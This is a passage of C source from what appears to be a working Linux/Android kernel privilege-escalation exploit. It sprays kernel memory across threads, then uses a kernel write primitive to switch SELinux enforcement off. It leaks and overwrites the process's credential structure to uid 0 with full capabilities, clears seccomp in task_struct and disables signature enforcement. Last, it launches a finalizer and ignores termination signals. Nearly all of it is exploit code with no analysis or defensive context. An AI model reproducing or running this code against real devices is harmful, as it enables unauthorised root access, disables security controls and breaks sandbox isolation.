		int made = 0, ok = 0, phases = 0, c;
		char cc[96];

		atomic_store_explicit(&g_spray_next, 0, memory_order_relaxed);
		atomic_store_explicit(&g_spray_stop, 0, memory_order_relaxed);
		atomic_store_explicit(&g_spray_done, 0, memory_order_relaxed);
		atomic_store_explicit(&g_spray_ok, 0, memory_order_relaxed);
		atomic_store_explicit(&g_spray_mask, 0, memory_order_relaxed);
		for (c = 0; c < 8; c++)
			atomic_store_explicit(&g_spray_ops[c], 0,
					      memory_order_relaxed);
		atomic_store_explicit(&g_spray_limit, p1,
				      memory_order_release);
		for (c = 0; c < H_SPRAY_THREADS; c++) {
			if (pthread_create(&th[c], NULL, h_spray_thread,
					   NULL) != 0)
				break;
			made++;
		}
		if (made == 0)
			h_park("spray_thread_fail");
		if (h_spray_wait_done(p1, 2000) != 0)
			hlog("SPRAY_TIMEOUT p=1 done=%u",
			     atomic_load(&g_spray_done));
		phases = 1;
		h_corectl_brief(cc, sizeof(cc));
		hlog("SPRAY_PHASE p=1 lim=%d done=%u ok=%u mask=0x%x ops=%u/%u/%u/%u/%u/%u/%u/%u corectl=%s",
		     p1, atomic_load(&g_spray_done), atomic_load(&g_spray_ok),
		     atomic_load(&g_spray_mask),
		     atomic_load(&g_spray_ops[0]),
		     atomic_load(&g_spray_ops[1]),
		     atomic_load(&g_spray_ops[2]),
		     atomic_load(&g_spray_ops[3]),
		     atomic_load(&g_spray_ops[4]),
		     atomic_load(&g_spray_ops[5]),
		     atomic_load(&g_spray_ops[6]),
		     atomic_load(&g_spray_ops[7]), cc);
		if (p2 > p1) {
			h_spray_warm("p2");
			atomic_store_explicit(&g_spray_limit, p2,
					      memory_order_release);
			if (h_spray_wait_done(p2, 2000) != 0)
				hlog("SPRAY_TIMEOUT p=2 done=%u",
				     atomic_load(&g_spray_done));
			phases = 2;
			h_corectl_brief(cc, sizeof(cc));
			hlog("SPRAY_PHASE p=2 lim=%d done=%u ok=%u mask=0x%x ops=%u/%u/%u/%u/%u/%u/%u/%u corectl=%s",
			     p2, atomic_load(&g_spray_done),
			     atomic_load(&g_spray_ok),
			     atomic_load(&g_spray_mask),
			     atomic_load(&g_spray_ops[0]),
			     atomic_load(&g_spray_ops[1]),
			     atomic_load(&g_spray_ops[2]),
			     atomic_load(&g_spray_ops[3]),
			     atomic_load(&g_spray_ops[4]),
			     atomic_load(&g_spray_ops[5]),
			     atomic_load(&g_spray_ops[6]),
			     atomic_load(&g_spray_ops[7]), cc);
		}
		if (nspray > p2) {
			atomic_store_explicit(&g_spray_limit, nspray,
					      memory_order_release);
			if (h_spray_wait_done(nspray, 2000) != 0)
				hlog("SPRAY_TIMEOUT p=3 done=%u",
				     atomic_load(&g_spray_done));
			phases = 3;
			h_corectl_brief(cc, sizeof(cc));
			hlog("SPRAY_PHASE p=3 lim=%d done=%u ok=%u mask=0x%x ops=%u/%u/%u/%u/%u/%u/%u/%u corectl=%s",
			     nspray, atomic_load(&g_spray_done),
			     atomic_load(&g_spray_ok),
			     atomic_load(&g_spray_mask),
			     atomic_load(&g_spray_ops[0]),
			     atomic_load(&g_spray_ops[1]),
			     atomic_load(&g_spray_ops[2]),
			     atomic_load(&g_spray_ops[3]),
			     atomic_load(&g_spray_ops[4]),
			     atomic_load(&g_spray_ops[5]),
			     atomic_load(&g_spray_ops[6]),
			     atomic_load(&g_spray_ops[7]), cc);
		}
		atomic_store_explicit(&g_spray_stop, 1, memory_order_release);
		for (c = 0; c < made; c++)
			pthread_join(th[c], NULL);
		ok = (int)atomic_load(&g_spray_ok);
		h_corectl_brief(cc, sizeof(cc));
		hlog("SPRAY_DONE ok=%d n=%d made=%d cpus=0x%x per_cpu=%u/%u/%u/%u/%u/%u/%u/%u main_cpu=%d phases=%d done=%u corectl=%s",
		     ok, nspray, made, atomic_load(&g_spray_mask),
		     atomic_load(&g_spray_ops[0]),
		     atomic_load(&g_spray_ops[1]),
		     atomic_load(&g_spray_ops[2]),
		     atomic_load(&g_spray_ops[3]),
		     atomic_load(&g_spray_ops[4]),
		     atomic_load(&g_spray_ops[5]),
		     atomic_load(&g_spray_ops[6]),
		     atomic_load(&g_spray_ops[7]),
		     sched_getcpu(), phases, atomic_load(&g_spray_done), cc);
		if (ok < nspray / 2)
			h_park("spray_failed");
	}

	/* Write #1: selinux_state.enforcing 1 -> 0 */
	if (h_do_write_unverified(slide + H_SYM_SELINUX_STATE, 1,
				  h_oracle_enforce0, "FLIP") != 0) {
		hlog("FLIP_FAIL no hit; parked");
		h_park("flip_fail");
	}
	hlog("FLIP_HIT enforce=%d ci=%d", h_read_enforce(), g_ci);

	/* Perf leak current cred (+ task candidates) */
	if (h_perf_leak(slide, &cred, task_cands, &ntask_cands) != 0)
		h_park("cred_leak_fail");
	if (h_capget(capd) != 0)
		memset(capd, 0, sizeof(capd));
	{
		uint32_t cur_eff = capd[0].effective;
		uint32_t want = 0xffffffffU;
		uint32_t delta = cur_eff - want; /* = cur + 1 */

		if (cur_eff != want) {
			if (h_do_write_unverified(cred + H_CRED_CAP_EFF_OFF,
						  delta, h_oracle_cap_eff0,
						  "CAP_EFF0") != 0) {
				hlog("CAP_EFF0_FAIL cur=%08x delta=%u",
				     cur_eff, delta);
				h_park("cap_eff_fail");
			}
		}
	}
	hlog("CAP_EFF0_HIT cap_eff=%08x ci=%d",
	     (h_capget(capd) == 0) ? capd[0].effective : 0, g_ci);

	/* kprobe smoke test (tracefs now writable with caps + permissive) */
	{
		uint64_t v = 0;

		if (h_kread64(cred + H_CRED_CAP_EFF_OFF, &v) != 0 ||
		    (uint32_t)v != 0xffffffffU) {
			hlog("KREAD_SMOKE_FAIL rc_val=0x%llx", (unsigned long long)v);
			h_park("kread_fail");
		}
		hlog("KREAD_OK cred_cap_eff0=%08x", (uint32_t)v);
	}
	h_scan_armed_children(g_ci);

	/* Full credential escalation (verified writes after cap_eff) */
	if (H_WSTAT(cred + H_CRED_UID_OFF, 0, "uid", HF_UID) != 0 ||
	    H_WSTAT(cred + H_CRED_EUID_OFF, 0, "euid", HF_EUID) != 0 ||
	    H_WSTAT(cred + H_CRED_FSUID_OFF, 0, "fsuid", HF_FSUID) != 0 ||
	    H_WSTAT(cred + H_CRED_GID_OFF, 0, "gid", HF_GID) != 0 ||
	    H_WSTAT(cred + H_CRED_EGID_OFF, 0, "egid", HF_EGID) != 0 ||
	    H_WSTAT(cred + H_CRED_SUID_OFF, 0, "suid", HF_SUID) != 0 ||
	    H_WSTAT(cred + H_CRED_SGID_OFF, 0, "sgid", HF_SGID) != 0 ||
	    H_WSTAT(cred + H_CRED_FSGID_OFF, 0, "fsgid", HF_FSGID) != 0) {
		h_park("cred_ids_fail");
	}
	if (H_WSTAT(cred + H_CRED_SECUREBITS_OFF, 0, "securebits",
		    HF_SECUREBITS) != 0)
		h_park("cred_securebits_fail");
	if (H_WSTAT(cred + H_CRED_CAP_PERM_OFF, 0xffffffffU,
		    "cap_permitted0", HF_CAP_PRM0) != 0 ||
	    H_WSTAT(cred + H_CRED_CAP_PERM_OFF + 4, 0xffffffffU,
		    "cap_permitted1", HF_CAP_PRM1) != 0 ||
	    H_WSTAT(cred + H_CRED_CAP_EFF_OFF + 4, 0xffffffffU,
		    "cap_effective1", HF_CAP_EFF1) != 0 ||
	    H_WSTAT(cred + H_CRED_CAP_BSET_OFF, 0xffffffffU,
		    "cap_bset0", HF_CAP_BND0) != 0 ||
	    H_WSTAT(cred + H_CRED_CAP_BSET_OFF + 4, 0xffffffffU,
		    "cap_bset1", HF_CAP_BND1) != 0) {
		h_park("cred_caps_fail");
	}
	hlog("CRED_ALL_OK uid=%d euid=%d gid=%d egid=%d ci=%d",
	     (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid(), g_ci);

	/* Find current task_struct and clear seccomp (TIF_SECCOMP then mode) */
	task = h_find_task(slide, cred, task_cands, ntask_cands);
	if (!task)
		h_park("task_not_found");
	{
		uint64_t flags64 = 0, mode64 = 0;
		uint32_t flags32, want_flags, mode32;

		if (g_task_extra_valid == 1) {
			flags64 = g_task_flags_val;
			mode64 = g_task_seccomp_mode;
		} else {
			if (h_kread64(task, &flags64) != 0) {
				hlog("TASK_FLAGS_READ_FAIL");
				h_park("task_flags_read");
			}
			if (h_kread64(task + H_TASK_SECCOMP_OFF,
				      &mode64) != 0) {
				hlog("SECCOMP_MODE_READ_FAIL");
				h_park("seccomp_mode_read");
			}
		}
		flags32 = (uint32_t)flags64;
		hlog("TASK flags_lo32=%08x seccomp_bit=%d",
		     flags32, (flags32 & H_TIF_SECCOMP) ? 1 : 0);
		if (flags32 & H_TIF_SECCOMP) {
			want_flags = flags32 - H_TIF_SECCOMP;
			if (h_write32_verified_get(task, want_flags,
						   "TIF_SECCOMP", NULL, NULL,
						   &flags32) != 0)
				h_park("tif_seccomp_fail");
		}
		mode32 = (uint32_t)mode64;
		hlog("SECCOMP mode=%u", mode32);
		if (mode32 != 0) {
			if (H_WSTAT(task + H_TASK_SECCOMP_OFF, 0,
				    "seccomp_mode", HF_SECCOMP) != 0)
				h_park("seccomp_mode_fail");
		}
	}
	h_verify_self_status("AFTER_SECCOMP");

	/* All write-primitive closes are finished: protect the remaining
	 * stale-pinet6 children before forking the helper so its
	 * hb-root-hold can copy them from the kfd-hold* keepers. */
	if (g_children_ready && !g_children_held)
		(void)h_hold_remaining_children("pre_helper");
	h_self_clear_sig_enforce();

	h_report_root_window();
	hlog("ENDGAME_LAUNCH finalizer uid=%d euid=%d ci=%d",
	     (int)getuid(), (int)geteuid(), g_ci);
	if (setenv("HYBRID_LOG", "/dev/null", 1) != 0 || h_launch_finalizer() != 0)
		h_park("finalizer_fork_fail");
	hlog("PARKED parent=%d ci=%d", (int)getpid(), g_ci);
	(void)signal(SIGHUP, SIG_IGN);
	(void)signal(SIGTERM, SIG_IGN);
	(void)signal(SIGINT, SIG_IGN);
	for (;;)
		(void)pause();
}
